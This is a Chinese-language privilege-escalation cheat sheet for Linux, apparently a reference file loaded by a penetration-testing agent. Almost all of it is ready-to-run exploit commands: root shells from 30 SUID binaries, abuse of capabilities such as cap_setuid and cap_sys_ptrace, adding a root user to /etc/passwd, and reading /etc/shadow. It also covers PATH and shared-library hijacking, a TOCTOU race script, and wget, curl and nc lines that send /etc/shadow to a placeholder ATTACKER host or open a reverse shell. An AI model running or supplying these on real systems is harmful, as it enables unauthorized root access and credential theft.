# SUID/SGID 与 Capabilities 利用技巧

> **加载判据**：当需要 SUID 二进制利用的具体命令（GTFOBins 前 30 项）、针对各 capability 的滥用技术以及自定义 SUID 利用方法论时加载本文档。
## 1. 前 30 个 SUID 二进制 — 利用命令

以下所有命令均假定该二进制已设置 SUID 位（`-rwsr-xr-x` 且属主为 root）。

### 1.1 Shell / 解释器

| # | 二进制 | 利用命令 | 备注 |
|---|---|---|---|
| 1 | `bash` | `bash -p` | `-p` 保留有效 UID |
| 2 | `sh` | `sh -p` | 与 bash 相同 |
| 3 | `dash` | `dash -p` | Debian 上常见 |
| 4 | `zsh` | `zsh` | 无需参数即降为 root |
| 5 | `csh` | `csh` | 继承 SUID |
| 6 | `python` | `python -c 'import os; os.execl("/bin/sh","sh","-p")'` | python2/3 均适用 |
| 7 | `perl` | `perl -e 'exec "/bin/sh";'` | — |
| 8 | `ruby` | `ruby -e 'exec "/bin/sh"'` | — |
| 9 | `lua` | `lua -e 'os.execute("/bin/sh")'` | — |
| 10 | `php` | `php -r 'pcntl_exec("/bin/sh", ["-p"]);'` | 需要 pcntl 扩展 |

### 1.2 文件读取器 / 编辑器

| # | 二进制 | 利用命令 | 备注 |
|---|---|---|---|
| 11 | `vim` / `vi` | `vim -c ':!/bin/sh'` | 或 `:set shell=/bin/sh` 后 `:shell` |
| 12 | `nano` | `nano /etc/shadow` → 读取哈希 | 无法直接拿 shell；用于文件读写 |
| 13 | `less` | `less /etc/shadow` → `!/bin/sh` | 按 `!` 后输入命令 |
| 14 | `more` | `more /etc/shadow` → `!/bin/sh` | 必须处于分页模式（终端窗口较小） |
| 15 | `ed` | `ed` → `!/bin/sh` | 行编辑器 |
| 16 | `man` | `man man` → `!/bin/sh` | 内部调用分页器（less） |
| 17 | `view` | `view -c ':!/bin/sh'` | vim 的只读变体 |

### 1.3 文件操作

| # | 二进制 | 利用命令 | 备注 |
|---|---|---|---|
| 18 | `cp` | `cp /etc/shadow /tmp/shadow` | 读取敏感文件；或覆写 `/etc/passwd` |
| 19 | `mv` | 用构造好的版本替换 `/etc/passwd` | 破坏性操作 —— 先备份 |
| 20 | `cat` | `cat /etc/shadow` | 只读 —— 离线破解哈希 |
| 21 | `tee` | `echo 'hacker:...:0:0::/root:/bin/bash' \| tee -a /etc/passwd` | 向文件追加内容 |
| 22 | `dd` | `dd if=/etc/shadow of=/tmp/shadow` | 原始文件复制 |

### 1.4 执行 / 实用工具

| # | 二进制 | 利用命令 | 备注 |
|---|---|---|---|
| 23 | `find` | `find . -exec /bin/sh -p \; -quit` | 经典 GTFOBins 手法 |
| 24 | `awk` | `awk 'BEGIN {system("/bin/sh -p")}'` | — |
| 25 | `env` | `env /bin/sh -p` | — |
| 26 | `nmap` | 旧版：`nmap --interactive` → `!sh`；新版：`nmap --script=<(echo 'os.execute("/bin/sh")')` | `--interactive` 在 5.21+ 已移除 |
| 27 | `strace` | `strace -o /dev/null /bin/sh -p` | 跟踪即执行 |
| 28 | `ltrace` | `ltrace -b -L /bin/sh -p` | 原理相同 |
| 29 | `taskset` | `taskset 1 /bin/sh -p` | CPU 亲和性封装即执行 |
| 30 | `time` | `time /bin/sh -p` | 计时封装器 |

### 1.5 带 SUID 的网络类二进制

| 二进制 | 利用方式 | 备注 |
|---|---|---|
| `wget` | `wget --post-file=/etc/shadow http://ATTACKER/` | 外带数据；或 `wget -O /etc/cron.d/rev http://ATTACKER/cron` |
| `curl` | `curl file:///etc/shadow`；`curl -o /etc/cron.d/rev http://ATTACKER/cron` | 读写文件 |
| `socat` | `socat stdin exec:/bin/sh,pty,stderr,setsid,sigint,sane` | 完整的 TTY root shell |
| `nc` / `ncat` | 以 root 身份建立绑定/反弹 shell | `nc -e /bin/sh ATTACKER PORT` |
## 2. 针对各 CAPABILITY 的利用

### 2.1 cap_setuid（最危险）

任何具备该 capability 的二进制都能把自己的 UID 改成 0。

```bash
# Python
/usr/bin/python3 = cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# Perl
/usr/bin/perl = cap_setuid+ep
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'

# PHP
/usr/bin/php = cap_setuid+ep
php -r 'posix_setuid(0); system("/bin/bash");'

# Ruby
/usr/bin/ruby = cap_setuid+ep
ruby -e 'Process::Sys.setuid(0); exec "/bin/bash"'

# Node.js
/usr/bin/node = cap_setuid+ep
node -e 'process.setuid(0); require("child_process").spawn("/bin/bash",{stdio:[0,1,2]})'
```

### 2.2 cap_dac_override（绕过文件权限）

无论属主/权限如何，都能读写任意文件。

```bash
# 若 vim 具备 cap_dac_override：
vim /etc/shadow          # 读取并编辑 shadow 文件
vim /etc/passwd          # 添加 root 级用户
vim /root/.ssh/authorized_keys   # 植入 SSH 公钥

# 若 python 具备 cap_dac_override：
python3 -c '
f = open("/etc/shadow"); print(f.read())
'
# 或写入：
python3 -c '
with open("/etc/passwd","a") as f:
    f.write("hacker:$1$xyz$hash:0:0::/root:/bin/bash\n")
'
```

### 2.3 cap_dac_read_search（读取任意文件）

```bash
# 若 tar 具备 cap_dac_read_search：
tar czf /tmp/shadow.tar.gz /etc/shadow
tar xzf /tmp/shadow.tar.gz -C /tmp/

# 若 base64 具备该能力：
base64 /etc/shadow | base64 -d
```

### 2.4 cap_sys_admin（挂载、BPF、命名空间）

```bash
# 挂载宿主文件系统（在容器场景中）
mkdir /mnt/host
mount /dev/sda1 /mnt/host
# 获得宿主的完全访问权限

# 通过 unshare 滥用（创建用户命名空间、重映射 UID）
unshare -r /bin/bash
# 此时在该命名空间内已是 root
```

### 2.5 cap_sys_ptrace（进程注入）

```bash
# 注入到 root 进程中
python3 << 'PYEOF'
import ctypes, sys

libc = ctypes.CDLL("libc.so.6")
PTRACE_ATTACH = 16
PTRACE_POKETEXT = 4
PTRACE_DETACH = 17

pid = int(sys.argv[1])  # root 进程的 PID
libc.ptrace(PTRACE_ATTACH, pid, 0, 0)
# ... 向进程内存注入 shellcode ...
PYEOF

# 更简单：若有 gdb 可直接使用
gdb -p <root_pid> -batch -ex 'call system("chmod +s /bin/bash")'
```

### 2.6 cap_net_raw（网络嗅探）

```bash
# 若 tcpdump 具备 cap_net_raw：
tcpdump -i eth0 -w /tmp/capture.pcap -c 1000

# 若 python 具备 cap_net_raw：
# 用 scapy 嗅探凭据
python3 -c '
from scapy.all import *
sniff(filter="tcp port 80", prn=lambda p: p.show(), count=50)
'
```

### 2.7 cap_fowner（更改文件属主）

```bash
# 把 /etc/shadow 的属主改为当前用户
python3 -c 'import os; os.chown("/etc/shadow", 1000, 1000)'
# 现在可以以普通用户身份读取/修改 shadow
```

### 2.8 cap_chown（更改任意文件属主）

```bash
# 与 cap_fowner 类似 —— 取得敏感文件的属主
chown $(id -u):$(id -g) /etc/shadow
```## 3. 自定义 SUID 二进制利用

### 3.1 方法论

```
发现了自定义 SUID 二进制？
│
├── 1. 识别二进制类型
│   ├── file /path/to/binary          → ELF？脚本封装？
│   └── strings /path/to/binary       → 查找硬编码路径、命令
│
├── 2. 分析行为
│   ├── strace /path/to/binary 2>&1   → 系统调用（open、exec、access）
│   ├── ltrace /path/to/binary 2>&1   → 库调用（system、popen）
│   └── 用各种输入运行                → 观察行为
│
├── 3. 寻找注入点
│   ├── 用用户输入调用 system()/popen()？ → 命令注入
│   ├── 从 PATH 打开文件？ → PATH 劫持
│   ├── 从可写目录加载共享库？ → 库劫持
│   ├── 从可写位置读取配置？ → 配置投毒
│   └── 用相对路径调用命令？ → PATH 劫持
│
└── 4. 利用
    ├── PATH 劫持：export PATH=/tmp:$PATH；创建 /tmp/<命令名>
    ├── 库劫持：把恶意 .so 放入可写的 RPATH/RUNPATH 目录
    ├── 命令注入：注入 shell 元字符
    └── 竞争条件：对被检查文件实施 TOCTOU
```

### 3.2 PATH 劫持示例

```bash
# 该二进制会执行 "service apache2 restart"（相对路径）
strings /usr/local/bin/suid_binary | grep service

# 在 PATH 中创建恶意的 "service"
echo '#!/bin/bash' > /tmp/service
echo 'cp /bin/bash /tmp/bash && chmod +s /tmp/bash' >> /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH

# 执行该 SUID 二进制
/usr/local/bin/suid_binary
# → /tmp/bash -p
```

### 3.3 通过 RPATH/RUNPATH 劫持共享库

```bash
# 检查 RPATH/RUNPATH
readelf -d /usr/local/bin/suid_binary | grep -i path
# RUNPATH: /home/user/lib

# 检查它依赖哪些库
ldd /usr/local/bin/suid_binary
# libcustom.so => not found

# 构造恶意库
cat > /tmp/evil.c << 'EOF'
#include <stdlib.h>
#include <unistd.h>
static void pwn() __attribute__((constructor));
void pwn() {
    setuid(0); setgid(0);
    system("/bin/bash -p");
}
EOF
gcc -shared -fPIC -o /home/user/lib/libcustom.so /tmp/evil.c

# 运行该 SUID 二进制 → 获得 root shell
```

### 3.4 TOCTOU 竞争条件

```bash
# 若 SUID 二进制先检查文件权限再读取该文件：
# access("/tmp/userfile", R_OK) → open("/tmp/userfile")

# 竞争：在检查与打开之间切换文件
while true; do
    ln -sf /home/user/allowed.txt /tmp/userfile
    ln -sf /etc/shadow /tmp/userfile
done &

# 反复运行该 SUID 二进制
while true; do
    /usr/local/bin/suid_binary /tmp/userfile 2>/dev/null | grep root && break
done
```## 4. 快速参考：CAPABILITY → 利用方式

| Capability | 攻击类型 | 影响 |
|---|---|---|
| `cap_setuid+ep` | 直接改 UID | **Root shell** |
| `cap_setgid+ep` | 直接改 GID | **Root 组** |
| `cap_dac_override+ep` | 读写任意文件 | **篡改 shadow/passwd** |
| `cap_dac_read_search+ep` | 读取任意文件 | **凭据转储** |
| `cap_sys_admin+ep` | 挂载、BPF、命名空间 | **访问宿主文件系统** |
| `cap_sys_ptrace+ep` | 进程注入 | **劫持 root 进程** |
| `cap_sys_module+ep` | 加载内核模块 | **内核 rootkit** |
| `cap_net_raw+ep` | 原始套接字 | **嗅探凭据** |
| `cap_fowner+ep` | 更改文件属主 | **夺取 shadow 属主** |
| `cap_chown+ep` | 更改任意属主 | **同 fowner** |
| `cap_kill+ep` | 向任意进程发信号 | **DoS / 竞争条件** |
| `cap_net_bind_service+ep` | 绑定 <1024 端口 | **服务仿冒** |
